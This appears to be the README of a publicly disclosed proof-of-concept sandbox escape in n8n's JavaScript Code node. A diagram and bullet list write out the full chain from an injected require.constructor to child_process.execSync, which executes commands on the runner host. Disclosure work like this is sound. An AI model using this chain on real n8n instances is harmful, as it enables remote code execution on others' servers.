n8n8shell VM Sandbox Escape → Remote Code Execution

**Disclosure: This vulnerability was reported to the n8n security team. They reviewed it and responded that it does not qualify as a security vulnerability. Since the vendor does not consider this a security issue, this PoC is being published publicly.**

Proof-of-concept exploit for a sandbox escape vulnerability in n8n's JavaScript task runner. The Code node sandbox uses node:vm with prototype hardening, but host-realm objects injected into the context expose their .constructor — the host Function — which compiles and executes code outside the sandbox, achieving full RCE on the runner host.

Affected: n8n 1.70.0 – 3.6.0  |  Severity: High (CVSS 8.8)  |  CWE: CWE-94

How It Works
Sandbox (node:vm)          Host Realm
┌──────────────────┐       ┌──────────────────┐
│  require          │──────▶│  Function (host)  │
│  .constructor     │       │  .call('return   │
│                   │       │   process')()     │
│                   │       │       │           │
│                   │       │       ▼           │
│                   │       │  process          │
│                   │       │  .mainModule      │
│                   │       │  .require('child_ │
│                   │       │   process')       │
│                   │       │  .execSync('id')  │
└──────────────────┘       └──────────────────┘


require, Buffer, setTimeout etc. are injected as host-realm objects
.constructor on any of them returns the host Function (not the frozen sandbox copy)
Function('return process')() runs in the host realm → returns real process
process.mainModule.require('child_process').execSync() → arbitrary command
